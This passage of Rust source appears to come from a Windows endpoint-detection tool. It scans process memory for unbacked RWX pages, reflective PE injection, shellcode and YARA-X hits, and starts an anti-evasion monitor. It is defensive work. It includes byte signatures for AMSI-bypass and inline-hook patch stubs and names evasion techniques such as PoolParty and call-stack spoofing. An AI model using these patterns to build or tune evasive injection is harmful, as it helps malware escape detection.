            reasons.push(format!(
                "W^X violation: {unbacked_rwx_regions} unbacked private RWX region(s) in non-JIT binary ({pname})"
            ));
        } else if reflective_pe_detected || !shellcode_hits.is_empty() || !yara_ram_hits.is_empty() {
            reasons.push(format!(
                "Unbacked private RWX regions ({unbacked_rwx_regions}) present alongside code-injection indicator"
            ));
        }
    }

    if !is_jit_process
        && unbacked_rwx_regions == 0
        && unbacked_exec_regions > 0
        && risk_score == 0.0
    {
        let rx_score = (15.0 + (unbacked_exec_regions as f64) * 4.0).min(40.0);
        risk_score = risk_score.max(rx_score);
        let pname = if process_name.is_empty() {
            "unknown"
        } else {
            process_name
        };
        reasons.push(format!(
            "{unbacked_exec_regions} unbacked private executable (non-RWX) region(s) in {pname}"
        ));
    }

    (risk_score.min(100.0), reasons)
}

fn elapsed_ms(t0: Instant) -> f64 {
    (t0.elapsed().as_secs_f64() * 1000.0 * 100.0).round() / 100.0
}

fn make_empty_memory_result(
    pid: u32,
    process_name: &str,
    is_jit: bool,
    t0: Instant,
    error: Option<String>,
) -> MemoryScanResult {
    MemoryScanResult {
        pid,
        process_name: process_name.to_string(),
        is_jit_process: is_jit,
        total_regions: 0,
        unbacked_exec_regions: 0,
        unbacked_rwx_regions: 0,
        reflective_pe_detected: false,
        risk_score: 0.0,
        risk_reasons: Vec::new(),
        suspicious_regions: Vec::new(),
        scan_ms: elapsed_ms(t0),
        error,
    }
}

#[cfg(windows)]
mod win32_mem {
    use super::*;
    use std::ffi::c_void;
    use std::mem::{size_of, zeroed};
    use windows_sys::Win32::Foundation::{
        CloseHandle, GetLastError, ERROR_ACCESS_DENIED, ERROR_INVALID_PARAMETER, HANDLE, HMODULE,
    };
    use windows_sys::Win32::System::Diagnostics::Debug::ReadProcessMemory;
    use windows_sys::Win32::System::Memory::{
        VirtualQueryEx, MEMORY_BASIC_INFORMATION, MEM_COMMIT, MEM_IMAGE, MEM_MAPPED, MEM_PRIVATE,
        PAGE_EXECUTE, PAGE_EXECUTE_READ, PAGE_EXECUTE_READWRITE, PAGE_EXECUTE_WRITECOPY,
        PAGE_GUARD,
    };
    use windows_sys::Win32::System::ProcessStatus::{
        K32EnumProcessModules, K32GetMappedFileNameW, K32GetModuleBaseNameW,
        K32GetModuleFileNameExW,
    };
    use windows_sys::Win32::System::Threading::{
        OpenProcess, PROCESS_QUERY_INFORMATION, PROCESS_VM_READ,
    };

    struct HandleGuard(HANDLE);

    impl Drop for HandleGuard {
        fn drop(&mut self) {
            if !self.0.is_null() {
                unsafe {
                    CloseHandle(self.0);
                }
            }
        }
    }

    fn is_exec_protect(base_protect: u32) -> bool {
        matches!(
            base_protect,
            PAGE_EXECUTE | PAGE_EXECUTE_READ | PAGE_EXECUTE_READWRITE | PAGE_EXECUTE_WRITECOPY
        )
    }

    fn protect_name(base_protect: u32) -> String {
        match base_protect {
            PAGE_EXECUTE => "PAGE_EXECUTE".to_string(),
            PAGE_EXECUTE_READ => "PAGE_EXECUTE_READ".to_string(),
            PAGE_EXECUTE_READWRITE => "PAGE_EXECUTE_READWRITE".to_string(),
            PAGE_EXECUTE_WRITECOPY => "PAGE_EXECUTE_WRITECOPY".to_string(),
            other => format!("0x{other:02x}"),
        }
    }

    fn mem_type_name(mem_type: u32) -> String {
        match mem_type {
            MEM_PRIVATE => "MEM_PRIVATE".to_string(),
            MEM_MAPPED => "MEM_MAPPED".to_string(),
            MEM_IMAGE => "MEM_IMAGE".to_string(),
            other => format!("0x{other:x}"),
        }
    }

    fn read_remote_bytes(handle: HANDLE, base_addr: usize, max_bytes: usize) -> Vec<u8> {
        if max_bytes == 0 {
            return Vec::new();
        }
        let mut buf = vec![0u8; max_bytes];
        let mut bytes_read: usize = 0;
        let ok = unsafe {
            ReadProcessMemory(
                handle,
                base_addr as *const c_void,
                buf.as_mut_ptr() as *mut c_void,
                max_bytes,
                &mut bytes_read,
            )
        };
        if ok == 0 || bytes_read == 0 {
            return Vec::new();
        }
        buf.truncate(bytes_read);
        buf
    }

    fn get_process_exe_path(handle: HANDLE) -> String {
        let mut buf = [0u16; 512];
        let len = unsafe {
            K32GetModuleFileNameExW(handle, std::ptr::null_mut(), buf.as_mut_ptr(), buf.len() as u32)
        };
        if len == 0 {
            return String::new();
        }
        String::from_utf16_lossy(&buf[..len as usize])
    }

    fn has_trusted_embedded_jit(handle: HANDLE, process_name: &str) -> bool {
        let name_l = process_name.trim().to_ascii_lowercase();
        if NEVER_JIT_BINARIES.contains(&name_l.as_str()) {
            return false;
        }
        let exe_l = get_process_exe_path(handle).to_ascii_lowercase();
        if !(exe_l.starts_with("c:\\program files\\")
            || exe_l.starts_with("c:\\program files (x86)\\"))
        {
            return false;
        }

        let mut mods: Vec<HMODULE> = vec![std::ptr::null_mut(); 512];
        let mut cb_needed: u32 = 0;
        let ok = unsafe {
            K32EnumProcessModules(
                handle,
                mods.as_mut_ptr(),
                (mods.len() * size_of::<HMODULE>()) as u32,
                &mut cb_needed,
            )
        };
        if ok == 0 {
            return false;
        }
        let count = ((cb_needed as usize) / size_of::<HMODULE>()).min(mods.len());
        let mut name_buf = [0u16; 260];

        for &hmod in &mods[..count] {
            let nlen = unsafe {
                K32GetModuleBaseNameW(handle, hmod, name_buf.as_mut_ptr(), name_buf.len() as u32)
            };
            if nlen > 0 {
                let dll = String::from_utf16_lossy(&name_buf[..nlen as usize]).to_ascii_lowercase();
                if EMBEDDED_JIT_DLLS.contains(&dll.as_str()) {
                    return true;
                }
            }
        }
        false
    }

    type UnbackedExecWalk = (usize, usize, usize, Vec<(usize, usize, u32, u32)>);

    /// Walk unbacked private executable candidates in `handle`.
    fn enumerate_unbacked_exec_candidates(handle: HANDLE, t0: Instant) -> UnbackedExecWalk {
        let mut mbi: MEMORY_BASIC_INFORMATION = unsafe { zeroed() };
        let mbi_size = size_of::<MEMORY_BASIC_INFORMATION>();
        let mut mapped_buf = [0u16; 512];

        let mut addr: usize = 0;
        let mut total_regions = 0usize;
        let mut unbacked_exec_regions = 0usize;
        let mut unbacked_rwx_regions = 0usize;
        let mut candidates: Vec<(usize, usize, u32, u32)> = Vec::new();

        while total_regions < MAX_REGIONS && addr < MAX_USER_ADDR_X64 {
            if (total_regions & 0xFF) == 0
                && total_regions > 0
                && t0.elapsed().as_secs_f64() * 1000.0 >= SCAN_WALK_TIME_BUDGET_MS
            {
                break;
            }

            let queried = unsafe {
                VirtualQueryEx(handle, addr as *const c_void, &mut mbi, mbi_size)
            };
            if queried == 0 {
                break;
            }

            total_regions += 1;
            let region_size = mbi.RegionSize;
            let base_addr = mbi.BaseAddress as usize;
            let protect = mbi.Protect;
            let base_protect = protect & 0xFF;
            let mem_type = mbi.Type;

            if mbi.State == MEM_COMMIT
                && is_exec_protect(base_protect)
                && (protect & PAGE_GUARD) == 0
                && mem_type == MEM_PRIVATE
            {
                let mapped_len = unsafe {
                    K32GetMappedFileNameW(
                        handle,
                        mbi.BaseAddress,
                        mapped_buf.as_mut_ptr(),
                        mapped_buf.len() as u32,
                    )
                };
                if mapped_len == 0 {
                    unbacked_exec_regions += 1;
                    if base_protect == PAGE_EXECUTE_READWRITE {
                        unbacked_rwx_regions += 1;
                    }
                    candidates.push((base_addr, region_size, base_protect, mem_type));
                }
            }

            if region_size == 0 {
                break;
            }
            match base_addr.checked_add(region_size) {
                Some(next) if next > addr => addr = next,
                _ => break,
            }
        }

        // Prioritize RWX pages first, then largest regions
        candidates.sort_by(|a, b| {
            let a_rwx = if a.2 == PAGE_EXECUTE_READWRITE { 0 } else { 1 };
            let b_rwx = if b.2 == PAGE_EXECUTE_READWRITE { 0 } else { 1 };
            a_rwx.cmp(&b_rwx).then_with(|| b.1.cmp(&a.1)).then_with(|| a.0.cmp(&b.0))
        });

        (total_regions, unbacked_exec_regions, unbacked_rwx_regions, candidates)
    }

    pub fn scan_process_memory_impl(
        pid: u32,
        process_name: &str,
        yarax: Option<&YaraXEngine>,
        gpu: Option<&GpuComputeEngine>,
    ) -> MemoryScanResult {
        let t0 = Instant::now();
        if pid == 0 {
            return make_empty_memory_result(pid, process_name, false, t0, Some("InvalidPID".to_string()));
        }

        let handle = unsafe { OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, 0, pid) };
        if handle.is_null() {
            let err_code = unsafe { GetLastError() };
            let err_label = match err_code {
                ERROR_ACCESS_DENIED => "AccessDenied".to_string(),
                ERROR_INVALID_PARAMETER => "NoSuchProcess".to_string(),
                other => format!("OpenProcessError({other})"),
            };
            let is_jit = is_jit_process_name(process_name);
            return make_empty_memory_result(pid, process_name, is_jit, t0, Some(err_label));
        }
        let _guard = HandleGuard(handle);

        let resolved_name = if process_name.trim().is_empty() {
            let exe = get_process_exe_path(handle);
            extract_basename(&exe)
        } else {
            process_name.trim().to_string()
        };

        let mut is_jit = is_jit_process_name(&resolved_name);

        let (total_regions, unbacked_exec_regions, unbacked_rwx_regions, candidates) =
            enumerate_unbacked_exec_candidates(handle, t0);

        let mut reflective_pe_detected = false;
        let mut pe_bases: Vec<String> = Vec::new();
        let mut reflective_markers: Vec<String> = Vec::new();
        let mut shellcode_hits: Vec<String> = Vec::new();
        let mut yara_ram_hits: Vec<String> = Vec::new();
        let mut suspicious_regions: Vec<MemoryRegionFinding> = Vec::new();
        let mut yara_regions_scanned = 0usize;

        for (base_addr, region_size, base_protect, mem_type) in
            candidates.into_iter().take(MAX_INSPECT_REGIONS)
        {
            let head_len = region_size.min(INSPECT_BYTES);
            let raw_head = read_remote_bytes(handle, base_addr, head_len);
            let insp = if raw_head.is_empty() {
                RegionInspection::default()
            } else {
                inspect_region_bytes(&raw_head)
            };

            let hex_base = format!("0x{base_addr:016x}");
            let has_pe = insp.has_pe_header;
            let has_sc = insp.shellcode_signature.is_some();

            if has_pe {
                reflective_pe_detected = true;
                pe_bases.push(hex_base.clone());
            }
            if let Some(marker) = insp.reflective_marker {
                reflective_pe_detected = true;
                reflective_markers.push(format!("{marker}@{hex_base}"));
            }
            if let Some(sc) = insp.shellcode_signature {
                shellcode_hits.push(format!("{sc}@{hex_base}"));
            }

            // v5.0 In-RAM YARA-X scan on suspicious unbacked private executable/RWX regions
            // (up to 512 KB per region, max 4 regions/PID).
            let mut region_yara_rules: Vec<String> = Vec::new();
            let should_yara_scan = yarax.is_some()
                && yara_regions_scanned < MAX_YARA_RAM_REGIONS
                && (base_protect == PAGE_EXECUTE_READWRITE
                    || has_pe
                    || insp.reflective_marker.is_some()
                    || has_sc
                    || !is_jit);

            if should_yara_scan {
                if let Some(yx) = yarax {
                    yara_regions_scanned += 1;
                    let ram_len = region_size.min(MAX_YARA_RAM_BYTES);
                    let ram_buf = if ram_len <= raw_head.len() {
                        raw_head.clone()
                    } else {
                        read_remote_bytes(handle, base_addr, ram_len)
                    };
                    if !ram_buf.is_empty() {
                        let skip_yara = if let Some(g) = gpu {
                            if ram_buf.len() >= MIN_GPU_OFFLOAD_BYTES {
                                let pre = g.analyze_buffer(&ram_buf);
                                let strictly_clean = !pre.warrants_deep_yara()
                                    && base_protect != PAGE_EXECUTE_READWRITE
                                    && !has_pe
                                    && !has_sc
                                    && insp.reflective_marker.is_none();
                                if strictly_clean {
                                    g.record_yara_skip();
                                }
                                strictly_clean
                            } else {
                                false
                            }
                        } else {
                            false
                        };
                        if !skip_yara {
                            let label = format!("ram:pid:{pid}@{hex_base}");
                            let hits = yx.scan_bytes(&ram_buf, &label, Some(pid));
                            for h in hits {
                                if !region_yara_rules.contains(&h.rule) {
                                    region_yara_rules.push(h.rule.clone());
                                }
                                yara_ram_hits.push(format!("{}@{hex_base}", h.rule));
                            }
                        }
                    }
                }
            }

            let snippet_hex = hex::encode(&raw_head[..raw_head.len().min(32)]);
            let reason = if !region_yara_rules.is_empty() {
                format!(
                    "In-RAM YARA-X hit ({}) in unbacked {}",
                    region_yara_rules.join(", "),
                    protect_name(base_protect)
                )
            } else if has_pe {
                "Reflective PE (MZ/PE header) in unbacked private executable memory".to_string()
            } else if let Some(marker) = insp.reflective_marker {
                format!("Reflective loader marker ({marker}) in unbacked executable memory")
            } else if let Some(sc) = insp.shellcode_signature {
                format!("Shellcode prologue ({sc}) in unbacked executable memory")
            } else if base_protect == PAGE_EXECUTE_READWRITE {
                "Unbacked MEM_PRIVATE RWX (W^X violation)".to_string()
            } else {
                "Unbacked MEM_PRIVATE executable page".to_string()
            };

            suspicious_regions.push(MemoryRegionFinding {
                base_address: hex_base,
                size_kb: ((region_size as f64) / 1024.0 * 10.0).round() / 10.0,
                protect: protect_name(base_protect),
                mem_type: mem_type_name(mem_type),
                has_pe_header: has_pe,
                shellcode_indicator: has_sc,
                reason,
                snippet_hex,
                yara_ram_matches: region_yara_rules,
            });
        }

        // Layer 2 Aether FP suppression for Program Files apps hosting embedded CLR/V8/Qt JIT
        // ONLY when no Reflective PE, shellcode, or YARA-X RAM hit was found.
        if !is_jit
            && unbacked_rwx_regions > 0
            && unbacked_rwx_regions <= 4
            && !reflective_pe_detected
            && shellcode_hits.is_empty()
            && yara_ram_hits.is_empty()
            && has_trusted_embedded_jit(handle, &resolved_name)
        {
            is_jit = true;
        }

        // Sort highest-signal findings first
        suspicious_regions.sort_by(|a, b| {
            let a_yara = if !a.yara_ram_matches.is_empty() { 0 } else { 1 };
            let b_yara = if !b.yara_ram_matches.is_empty() { 0 } else { 1 };
            let a_pe = if a.has_pe_header { 0 } else { 1 };
            let b_pe = if b.has_pe_header { 0 } else { 1 };
            let a_sc = if a.shellcode_indicator { 0 } else { 1 };
            let b_sc = if b.shellcode_indicator { 0 } else { 1 };
            let a_rwx = if a.protect == "PAGE_EXECUTE_READWRITE" { 0 } else { 1 };
            let b_rwx = if b.protect == "PAGE_EXECUTE_READWRITE" { 0 } else { 1 };
            a_yara
                .cmp(&b_yara)
                .then_with(|| a_pe.cmp(&b_pe))
                .then_with(|| a_sc.cmp(&b_sc))
                .then_with(|| a_rwx.cmp(&b_rwx))
                .then_with(|| {
                    b.size_kb
                        .partial_cmp(&a.size_kb)
                        .unwrap_or(std::cmp::Ordering::Equal)
                })
        });

        let (risk_score, risk_reasons) = score_memory_scan(
            &resolved_name,
            is_jit,
            unbacked_exec_regions,
            unbacked_rwx_regions,
            reflective_pe_detected,
            &pe_bases,
            &reflective_markers,
            &shellcode_hits,
            &yara_ram_hits,
        );

        MemoryScanResult {
            pid,
            process_name: resolved_name,
            is_jit_process: is_jit,
            total_regions,
            unbacked_exec_regions,
            unbacked_rwx_regions,
            reflective_pe_detected,
            risk_score,
            risk_reasons,
            suspicious_regions,
            scan_ms: elapsed_ms(t0),
            error: None,
        }
    }

    pub fn scan_pid_ram_with_yarax_impl(
        pid: u32,
        yarax: &YaraXEngine,
    ) -> (usize, Vec<YaraXMatch>, Option<String>) {
        let t0 = Instant::now();
        let handle = unsafe { OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, 0, pid) };
        if handle.is_null() {
            let err_code = unsafe { GetLastError() };
            let err_label = match err_code {
                ERROR_ACCESS_DENIED => "AccessDenied".to_string(),
                ERROR_INVALID_PARAMETER => "NoSuchProcess".to_string(),
                other => format!("OpenProcessError({other})"),
            };
            return (0, Vec::new(), Some(err_label));
        }
        let _guard = HandleGuard(handle);

        let (_, _, _, candidates) = enumerate_unbacked_exec_candidates(handle, t0);
        let mut scanned = 0usize;
        let mut all_matches = Vec::new();

        for (base_addr, region_size, _, _) in candidates.into_iter().take(MAX_YARA_RAM_REGIONS) {
            let read_len = region_size.min(MAX_YARA_RAM_BYTES);
            let buf = read_remote_bytes(handle, base_addr, read_len);
            if buf.is_empty() {
                continue;
            }
            scanned += 1;
            let label = format!("ram:pid:{pid}@0x{base_addr:016x}");
            all_matches.extend(yarax.scan_bytes(&buf, &label, Some(pid)));
        }

        (scanned, all_matches, None)
    }
}

#[cfg(not(windows))]
mod win32_mem {
    use super::*;

    pub fn scan_process_memory_impl(
        pid: u32,
        process_name: &str,
        _yarax: Option<&YaraXEngine>,
        _gpu: Option<&GpuComputeEngine>,
    ) -> MemoryScanResult {
        let t0 = Instant::now();
        make_empty_memory_result(
            pid,
            process_name,
            is_jit_process_name(process_name),
            t0,
            Some("UnsupportedPlatform".to_string()),
        )
    }

    pub fn scan_pid_ram_with_yarax_impl(
        _pid: u32,
        _yarax: &YaraXEngine,
    ) -> (usize, Vec<YaraXMatch>, Option<String>) {
        (0, Vec::new(), Some("UnsupportedPlatform".to_string()))
    }
}

fn scan_pid_ram_with_yarax(
    pid: u32,
    yarax: &YaraXEngine,
) -> (usize, Vec<YaraXMatch>, Option<String>) {
    win32_mem::scan_pid_ram_with_yarax_impl(pid, yarax)
}

/// Inspect a live Windows process's virtual address space for unbacked RWX pages,
/// Reflective PE injection, shellcode prologues, and optional in-RAM YARA-X signatures.
pub fn scan_process_memory(
    pid: u32,
    process_name: &str,
    yarax: Option<&YaraXEngine>,
) -> MemoryScanResult {
    win32_mem::scan_process_memory_impl(pid, process_name, yarax, None)
}

/// Inspect a live Windows process with optional GPU compute pre-filtering.
pub fn scan_process_memory_with_gpu(
    pid: u32,
    process_name: &str,
    yarax: Option<&YaraXEngine>,
    gpu: Option<&GpuComputeEngine>,
) -> MemoryScanResult {
    win32_mem::scan_process_memory_impl(pid, process_name, yarax, gpu)
}

fn candidate_priority_key(proc: &LiveProcess) -> (u8, i64, i64, i64, i64) {
    let name = proc.name.trim().to_ascii_lowercase();
    let exe = proc.exe.trim().to_ascii_lowercase();
    let username = proc.username.trim().to_ascii_lowercase();
    let sig = proc.signature_status.trim().to_ascii_uppercase();
    let is_jit = is_jit_process_name(&name);

    let is_system_account = ["nt authority\\", "system", "local service", "network service"]
        .iter()
        .any(|tok| username.contains(tok));
    let is_protected_os = SYSTEM_PROTECTED_NAMES.contains(&name.as_str());
    let is_unsigned = matches!(
        sig.as_str(),
        "UNSIGNED" | "NOTSIGNED" | "HASHMISMATCH" | "NOTTRUSTED"
    );
    let in_suspicious_dir = SUSPICIOUS_PATH_MARKERS.iter().any(|m| exe.contains(m));
    let is_lolbin = HIGH_PRIORITY_NON_JIT_NAMES.contains(&name.as_str());

    let tier = if is_protected_os {
        6
    } else if !is_jit && (is_unsigned || in_suspicious_dir || proc.risk_score >= 40.0 || is_lolbin)
    {
        0
    } else if is_jit
        && (is_unsigned || in_suspicious_dir || proc.risk_score >= 50.0 || proc.is_script_interpreter)
    {
        1
    } else if !is_jit && !is_system_account && (proc.external_socket_count > 0 || proc.risk_score > 0.0)
    {
        2
    } else if !is_jit && !is_system_account {
        3
    } else if !is_system_account {
        4
    } else {
        5
    };

    let io_score = ((proc.read_mbps + proc.write_mbps) * 10.0) as i64;
    let mem_score = (proc.memory_mb * 10.0) as i64;
    (
        tier,
        -(proc.risk_score as i64),
        -(proc.external_socket_count as i64),
        -io_score,
        -mem_score,
    )
}

/// Prioritize and scan up to `max_procs` (default 24 if 0, clamped 1..=64) live processes
/// for virtual memory injection, W^X violations, and optional in-RAM YARA-X hits.
pub fn scan_priority_processes(
    processes: &[LiveProcess],
    max_procs: usize,
    yarax: Option<&YaraXEngine>,
) -> MemoryOverview {
    scan_priority_processes_with_gpu(processes, max_procs, yarax, None)
}

/// Prioritize and scan up to `max_procs` live processes with optional GPU compute
/// entropy/signature pre-filtering before CPU YARA-X confirmation.
pub fn scan_priority_processes_with_gpu(
    processes: &[LiveProcess],
    max_procs: usize,
    yarax: Option<&YaraXEngine>,
    gpu: Option<&GpuComputeEngine>,
) -> MemoryOverview {
    let cap = if max_procs == 0 {
        24
    } else {
        max_procs.clamp(1, 64)
    };

    let own_pid = std::process::id();
    let mut seen_pids = HashSet::new();
    let mut candidates: Vec<&LiveProcess> = Vec::new();

    for p in processes {
        if p.pid <= 4 || p.pid == own_pid || !seen_pids.insert(p.pid) {
            continue;
        }
        if p.name.eq_ignore_ascii_case("tracebox.exe") {
            continue;
        }
        candidates.push(p);
    }

    candidates.sort_by_key(|p| candidate_priority_key(p));

    let mut findings: Vec<MemoryScanResult> = Vec::new();
    let mut scanned_ok = 0usize;
    let max_attempts = (cap * 3).max(cap + 12);

    for (attempts, proc) in candidates.into_iter().enumerate() {
        if scanned_ok >= cap || attempts >= max_attempts {
            break;
        }
        let res = scan_process_memory_with_gpu(proc.pid, &proc.name, yarax, gpu);
        if res.error.is_some() {
            continue;
        }
        scanned_ok += 1;
        findings.push(res);
    }

    findings.sort_by(|a, b| {
        let a_yara = a
            .suspicious_regions
            .iter()
            .map(|r| r.yara_ram_matches.len())
            .sum::<usize>();
        let b_yara = b
            .suspicious_regions
            .iter()
            .map(|r| r.yara_ram_matches.len())
            .sum::<usize>();
        b.risk_score
            .partial_cmp(&a.risk_score)
            .unwrap_or(std::cmp::Ordering::Equal)
            .then_with(|| b_yara.cmp(&a_yara))
            .then_with(|| b.reflective_pe_detected.cmp(&a.reflective_pe_detected))
            .then_with(|| b.unbacked_rwx_regions.cmp(&a.unbacked_rwx_regions))
            .then_with(|| b.unbacked_exec_regions.cmp(&a.unbacked_exec_regions))
            .then_with(|| a.process_name.to_ascii_lowercase().cmp(&b.process_name.to_ascii_lowercase()))
    });

    let rwx_violations = findings
        .iter()
        .filter(|f| {
            let has_yara = f
                .suspicious_regions
                .iter()
                .any(|r| !r.yara_ram_matches.is_empty());
            f.unbacked_rwx_regions > 0
                && (!f.is_jit_process || f.reflective_pe_detected || has_yara)
        })
        .count();

    let reflective_pe_hits = findings.iter().filter(|f| f.reflective_pe_detected).count();

    MemoryOverview {
        scanned_processes: scanned_ok,
        findings,
        rwx_violations,
        reflective_pe_hits,
        last_scan_ts: utc_now_iso(),
    }
}

// ============================================================================
// Wave 2 Anti-Evasion Memory v2 (COW Stomping, HWBP, VEH, Sleeping, PoolParty, CALL)
// ============================================================================

const MAX_ANTI_EVASION_FINDINGS: usize = 128;

/// Decodes `K32QueryWorkingSetEx` `PSAPI_WORKING_SET_EX_BLOCK.Flags` into
/// `(valid, shared, shared_original)`. Copy-on-write stomping occurs when
/// `valid == true && shared_original == false`.
#[inline]
pub fn decode_working_set_ex_flags(flags: usize) -> (bool, bool, bool) {
    let valid = (flags & 1) != 0;
    let shared = ((flags >> 15) & 1) != 0;
    let shared_original = ((flags >> 30) & 1) != 0;
    (valid, shared, shared_original)
}

/// Pure x64 `CALL`-precedence verifier: inspects up to 7 bytes immediately before a
/// return address `ret_ip` and checks if they end with a valid x64 `CALL` instruction:
/// - `E8 rel32` (5 B)
/// - `FF 15 disp32` (6 B RIP-relative indirect call)
/// - `FF /2` (2..7 B indirect register/memory call with optional REX/SIB/disp)
pub fn is_valid_x64_call_preceding_bytes(tail7: &[u8]) -> bool {
    if tail7.len() < 2 {
        return false;
    }
    let len = tail7.len();
    // 1. 5-byte direct relative CALL: E8 rel32
    if len >= 5 && tail7[len - 5] == 0xE8 {
        return true;
    }
    // 2. 6-byte RIP-relative indirect CALL: FF 15 disp32 (or 7-byte REX + FF 15 disp32)
    if len >= 6 && tail7[len - 6] == 0xFF && tail7[len - 5] == 0x15 {
        return true;
    }
    if len >= 7 && (tail7[len - 7] & 0xF0) == 0x40 && tail7[len - 6] == 0xFF && tail7[len - 5] == 0x15 {
        return true;
    }
    // 3. 2-byte register indirect CALL: FF D0..D7 (mod=11, reg=/2)
    if tail7[len - 2] == 0xFF && (tail7[len - 1] & 0xF8) == 0xD0 {
        return true;
    }
    // 4. 2..4 byte [reg] / [reg+disp8] / [SIB+disp8]: FF ModRM (reg==2)
    if len >= 2 && tail7[len - 2] == 0xFF {
        let modrm = tail7[len - 1];
        let md = modrm >> 6;
        let reg = (modrm >> 3) & 0x07;
        let rm = modrm & 0x07;
        if reg == 2 && md == 0 && rm != 4 && rm != 5 {
            return true;
        }
    }
    if len >= 3 && tail7[len - 3] == 0xFF {
        let modrm = tail7[len - 2];
        let md = modrm >> 6;
        let reg = (modrm >> 3) & 0x07;
        let rm = modrm & 0x07;
        if reg == 2 && ((md == 1 && rm != 4) || (md == 0 && rm == 4)) {
            return true;
        }
    }
    if len >= 4 && tail7[len - 4] == 0xFF {
        let modrm = tail7[len - 3];
        let md = modrm >> 6;
        let reg = (modrm >> 3) & 0x07;
        let rm = modrm & 0x07;
        if reg == 2 && md == 1 && rm == 4 {
            return true;
        }
    }
    // 5. 6-byte [reg+disp32] CALL: FF ModRM(mod=2, reg=2, rm!=4) disp32
    if len >= 6 && tail7[len - 6] == 0xFF {
        let modrm = tail7[len - 5];
        let md = modrm >> 6;
        let reg = (modrm >> 3) & 0x07;
        let rm = modrm & 0x07;
        if reg == 2 && md == 2 && rm != 4 {
            return true;
        }
    }
    // 6. 7-byte [SIB+disp32] CALL: FF ModRM(mod=2, reg=2, rm=4) SIB disp32
    if len >= 7 && tail7[len - 7] == 0xFF {
        let modrm = tail7[len - 6];
        let md = modrm >> 6;
        let reg = (modrm >> 3) & 0x07;
        let rm = modrm & 0x07;
        if reg == 2 && md == 2 && rm == 4 {
            return true;
        }
    }
    false
}

/// Checks if a byte prefix at a stomped function start matches common inline-hook / AMSI patch stubs.
pub fn looks_like_inline_patch_bytes(head: &[u8]) -> bool {
    if head.is_empty() {
        return false;
    }
    head[0] == 0xE9
        || head[0] == 0xC3
        || head.starts_with(&[0xFF, 0x25])
        || head.starts_with(&[0x48, 0xB8])
        || head.starts_with(&[0x31, 0xC0, 0xC3])
        || head.starts_with(&[0x33, 0xC0, 0xC3])
        || head.starts_with(&[0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3])
}

/// Stateful Wave 2 Anti-Evasion v2 Monitor coordinating real-time ETW hooks and periodic sweeps.
pub struct AntiEvasionMonitor {
    overview: RwLock<AntiEvasionOverview>,
    etw_findings: Mutex<VecDeque<AntiEvasionFinding>>,
    dedupe: Mutex<HashSet<String>>,
    dup_handle_recent: Mutex<HashMap<u32, Instant>>,
    recent_mem_flips: Mutex<HashMap<u32, Instant>>,
}

impl Default for AntiEvasionMonitor {
    fn default() -> Self {
        Self::new()
    }
}

impl AntiEvasionMonitor {
    pub fn new() -> Self {
        Self {
            overview: RwLock::new(AntiEvasionOverview {
                scanned_at: utc_now_iso(),
                ..Default::default()
            }),
            etw_findings: Mutex::new(VecDeque::with_capacity(64)),
            dedupe: Mutex::new(HashSet::new()),
            dup_handle_recent: Mutex::new(HashMap::new()),
            recent_mem_flips: Mutex::new(HashMap::new()),
        }
    }

    pub fn push_etw_finding(&self, finding: AntiEvasionFinding) -> bool {
        let key = format!("{}:{}:{}", finding.detector, finding.pid, finding.address);
        if let Ok(mut d) = self.dedupe.lock() {
            if d.len() > 2048 {
                d.clear();
            }
            if !d.insert(key) {
                return false;
            }
        }
        if let Ok(mut q) = self.etw_findings.lock() {
            q.push_front(finding.clone());
            while q.len() > 64 {
                q.pop_back();
            }
        }
        if let Ok(mut ov) = self.overview.write() {
            match finding.detector.as_str() {
                "cow_stomping" => ov.cow_stomping_hits += 1,
                "hwbp_amsi_etw" => ov.hwbp_hits += 1,
                "veh_hook" => ov.veh_hook_hits += 1,
                "sleeping_beacon" => ov.sleeping_beacon_hits += 1,
                "poolparty_tp" => ov.poolparty_hits += 1,
                "etw_call_spoof" => ov.call_stack_spoof_hits += 1,
                _ => {}
            }
            ov.findings.insert(0, finding);
            ov.findings.truncate(MAX_ANTI_EVASION_FINDINGS);
            ov.total_findings = ov.findings.len();
        }
        true
    }

    pub fn on_etw_memory_flip(
        &self,
        pid: u32,
        process_name: &str,
        base_addr: u64,
        region_size: u64,
        protect: u32,
        yarax: &YaraXEngine,
    ) -> Option<AntiEvasionFinding> {
        if !is_pid_safe_to_inspect_or_contain(pid, process_name, "") {
            return None;
        }
        // PAGE_READWRITE (0x04), PAGE_EXECUTE_READ (0x20), PAGE_EXECUTE_READWRITE (0x40)
        if !matches!(protect & 0xFF, 0x04 | 0x20 | 0x40) {
            return None;
        }
        if let Ok(mut flips) = self.recent_mem_flips.lock() {
            if flips.len() > 512 {
                flips.clear();
            }
            flips.insert(pid, Instant::now());
        }
        #[cfg(windows)]
        {
            let res = win32_anti_evasion::scan_etw_memory_region(
                pid,
                process_name,
                base_addr,
                region_size,
                protect,
                yarax,
            );
            if let Some(ref f) = res {
                self.push_etw_finding(f.clone());
            }
            res
        }
        #[cfg(not(windows))]
        {
            let _ = (base_addr, region_size, yarax);
            None
        }
    }

    pub fn on_etw_dup_handle(
        &self,
        src_pid: u32,
        target_pid: u32,
        desired_access: u32,
        target_name: &str,
    ) -> Option<AntiEvasionFinding> {
        // PROCESS_DUP_HANDLE = 0x0040, PROCESS_ALL_ACCESS = 0x1F0FFF
        if (desired_access & 0x0040) == 0 && desired_access != 0x001F_0FFF {
            return None;
        }
        if !is_pid_safe_to_inspect_or_contain(target_pid, target_name, "") {
            return None;
        }
        if let Ok(mut m) = self.dup_handle_recent.lock() {
            if m.len() > 512 {
                m.clear();
            }
            m.insert(target_pid, Instant::now());
        }
        #[cfg(windows)]
        {
            let res = win32_anti_evasion::inspect_poolparty_pid(target_pid, target_name, Some(src_pid));
            if let Some(ref f) = res {
                self.push_etw_finding(f.clone());
            }
            res
        }
        #[cfg(not(windows))]
        {
            let _ = src_pid;
            None
        }
    }

    pub fn validate_etw_call_stack(
        &self,
        pid: u32,
        process_name: &str,
        stack_ips: &[u64],
    ) -> Option<AntiEvasionFinding> {
        if stack_ips.is_empty() || !is_pid_safe_to_inspect_or_contain(pid, process_name, "") {
            return None;
        }
        #[cfg(windows)]
        {
            let res = win32_anti_evasion::validate_etw_call_stack_win32(pid, process_name, stack_ips);
            if let Some(ref f) = res {
                self.push_etw_finding(f.clone());
            }
            res
        }
        #[cfg(not(windows))]
        {
            None
        }
    }

    /// Runs the 6 Wave 2 Anti-Evasion detectors over priority candidate processes.
